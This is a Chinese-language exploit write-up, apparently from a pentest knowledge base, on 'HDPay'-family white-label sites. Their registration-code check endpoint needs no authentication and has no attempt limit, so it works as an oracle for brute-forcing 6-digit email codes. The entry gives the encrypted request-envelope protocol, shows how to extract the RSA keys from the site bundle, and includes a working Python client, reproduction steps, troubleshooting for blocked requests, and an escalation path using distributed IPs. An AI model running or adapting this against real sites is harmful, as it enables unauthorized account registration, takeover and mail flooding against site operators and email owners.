# HDPay 系白标站 /auth/register/check/{account}/{code} 验证码校验免认证且无尝试次数限制

> 通用化：`<HOST>` 为目标主站，`<email>` 为自控/一次性邮箱。密钥与信封参数一律从目标本站 bundle 现取，不要跨站套用。

## 1. 结论

- `POST /api/<随机32位GUID>` 信封内 `path=/auth/register/check/<email>/<code>`，`method=GET`：**无需登录、无需图形验证码、无 Token**。
- 响应语义可精确判读：
  - `{"code":500,"message":"验证码不正确"}` → 该邮箱**有有效验证码**，但本次猜错。
  - `{"code":500,"message":"验证码已经不存在或者已经失效"}` → 该邮箱**未发码或码已过期**。
- 对同一账号连续 35+ 次错猜：无「尝试次数过多」、无账号锁定、验证码不作废（码状态存活 >15min）。
- 配套 `/auth/register/send/emailCode/<email>` 不校验图形码（假 `code`/`key` 也返回 SUCCESS），因此可对**任意邮箱**先发码、再在线枚举 6 位注册码。
- 边界：真实接管受 6 位熵（100 万种）、码有效期与边缘 ~0.5 req/s/IP 限速约束。单 IP 在 TTL 内不可行；分布式 IP 在 TTL 窗口内理论可行。故定级 medium，不应夸大为已接管。
- 与本目标另一条 kb#39495 的区别：那条是 `send/emailCode` 缺图形码（定级 low，只做邮件轰炸）；本条是 `check` 接口缺失尝试次数限制与锁定（真正的暴力枚举 oracle）。同一套信封协议。

## 2. 前置条件

| 项 | 要求 |
|---|---|
| 目标 | HDPay 系前端（`/pc.html` 通常只有一个 iframe → `/index.html` + Vite bundle） |
| 能力 | 能从 bundle 取 `API_PUBLIC_KEY` / `API_PRIVATE_KEY`（见 kb#39485） |
| 凭据 | 无需账号 / Cookie / Token / 图形码 |
| 网络 | 该站经 mitm/记录代理会 502 → 必须 `trust_env=False` / `curl --noproxy '*'` 直连 |
| 节奏 | 2–7s 间隔，串行；边缘约 0.5 req/s/IP，别并发 |

## 3. 信封协议（服务端硬性要求，缺一即 403）

```
POST https://<HOST>/api/<随机32位GUID>
Content-Type: application/json
reqid: <与明文内 reqid 相同的 GUID>
encrypt-key: base64( RSA_PKCS1v15( API_PUBLIC_KEY, base64(aesKey) ) )

body: base64( AES-256-ECB-PKCS7( aesKey, 明文JSON ) )
```

- `aesKey`：32 位随机字母数字（ASCII 当 key 用，即 AES-256-ECB）。
- 明文 JSON：
  ```json
  {"method":"GET","path":"/auth/register/check/<email>/<code>","params":{}}
  ```
  发码用：
  ```json
  {"method":"GET","path":"/auth/register/send/emailCode/<email>","params":{"code":"0000","key":"test"}}
  ```
- 响应：整段 base64，按 RSA 私钥位数分块（本族常见 1024-bit = 128 字节）做 PKCS1_v1_5 解密，拼接后 `urldecode`（`+` 还原成空格）。

## 4. 复现步骤（四步定型）

1. **建立码状态**：`send/emailCode/<自控邮箱>`，`code/key` 填任意假值 → `{"code":200,"message":"SUCCESS"}`。
2. **打阳性 oracle**：`check/<同一邮箱>/000000` → `{"code":500,"message":"验证码不正确"}`（码存在，猜错）。
3. **验无锁定**：依次 `200000,200001,200002,...`（≥2s 间隔）→ 全部「验证码不正确」；35+ 次后仍无次数上限/锁定，码不作废。
4. **阴性对照**：`check/<从未发码邮箱>/000000` → `{"code":500,"message":"验证码已经不存在或者已经失效"}`。
   → 两个文案可精确区分，说明正确猜测会返回成功态（例如 SUCCESS / 校验通过）。

## 5. 判据表

| 观察 | 结论 |
|---|---|
| send/emailCode + 假 code/key → `{"code":200,"message":"SUCCESS"}` | 发码通道未校验图形码，可对任意邮箱建码 |
| check/…/000000 返回「验证码不正确」 | 该邮箱有有效码，进入比对分支（oracle 可用） |
| 连打 35+ 次仍无锁定、码不作废 | 缺少尝试次数限制与锁定，可在线枚举 |
| 未发码邮箱返回「验证码已经不存在或者已经失效」 | 两文案可判读码状态，对照成立 |
| check 也要求图形码 / 返回统一文案不可区分 | 该站已修复或路径/参数不同，不成立 |

## 6. 参考实现

```python
import json, os, base64, random, string, re, uuid, urllib.parse
import requests, urllib3
from Crypto.Cipher import AES, PKCS1_v1_5
from Crypto.PublicKey import RSA
from Crypto.Util.Padding import pad
urllib3.disable_warnings()

HOST = "https://<HOST>"
t = open('index.js', encoding='utf-8', errors='ignore').read()
pub_b64  = re.search(r'API_PUBLIC_KEY",?"([^"]+)"',  t).group(1)
priv_b64 = re.search(r'API_PRIVATE_KEY",?"([^"]+)"', t).group(1)
PUB  = RSA.import_key(base64.b64decode(pub_b64))
PRIV = RSA.import_key(base64.b64decode(priv_b64))
CHUNK = PRIV.size_in_bytes()          # 换站现算，别写死 128

def call(path, params=None, method="GET"):
    key   = ''.join(random.choice(string.ascii_letters + string.digits) for _ in range(32))
    reqid = uuid.uuid4().hex.upper()
    payload = {"method": method, "path": path, "params": params or {}}
    body = json.dumps(payload, separators=(',', ':'), ensure_ascii=False)
    enc  = AES.new(key.encode(), AES.MODE_ECB).encrypt(pad(body.encode(), 16))
    ct   = PKCS1_v1_5.new(PUB).encrypt(base64.b64encode(key.encode()))
    r = requests.post(HOST + "/api/" + uuid.uuid4().hex.upper(),
                      data=base64.b64encode(enc).decode(),
                      headers={"Content-Type": "application/json", "reqid": reqid,
                               "encrypt-key": base64.b64encode(ct).decode(),
                               "User-Agent": "Mozilla/5.0"},
                      verify=False, timeout=25, proxies=None)  # 关键：不继承系统代理
    raw = base64.b64decode((r.text or "").strip() or b"")
    ci = PKCS1_v1_5.new(PRIV)
    pt = b"".join(ci.decrypt(raw[i:i+CHUNK], b"__FAIL__") for i in range(0, len(raw), CHUNK))
    return {"status": r.status_code,
            "decrypted": urllib.parse.unquote(pt.decode(errors="replace").replace("+", "%20"))[:800]}

if __name__ == "__main__":
    print("send   :", call(f"/auth/register/send/emailCode/<email>", {"code": "0000", "key": "test"}))
    print("check  :", call(f"/auth/register/check/<email>/000000"))
    print("control:", call(f"/auth/register/check/<never-sent-email>/000000"))
```

## 7. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| 403 `H5非法请求` / `错误请求-10` | 没带信封、AES 用了 CBC/带 IV、`encrypt-key` 传了 hex 而非 base64 |
| 连接 502 / TLS 异常 | 走了系统代理，改 `proxies=None` / `trust_env=False` / `curl --noproxy '*'` |
| 200 但 body 是 HTML | bundle hash 过期打到 SPA 兜底，回 `/index.html` 重取真实文件名 |
| 解密乱码或全是哨兵 | 密钥已轮换（每站现取）或分块长度不对（用 `PRIV.size_in_bytes()`） |
| check 也回「图形验证码已过期」 | 已修复，或路径/参数名不同（去 bundle 看该接口真实参数） |

## 8. 影响与升级路径

- 直接：免认证、免图形码的 6 位码在线枚举 oracle，可对任意邮箱先发码再枚举。
- 约束：6 位熵 + TTL + ~0.5 req/s/IP 边缘限速 → 单 IP 不可行；分布式 IP 在 TTL 窗口内理论可行。
- 升级：若目标把该 check 也用于改密/换绑等敏感流程，价值随之上升；但涉及写操作须单独授权。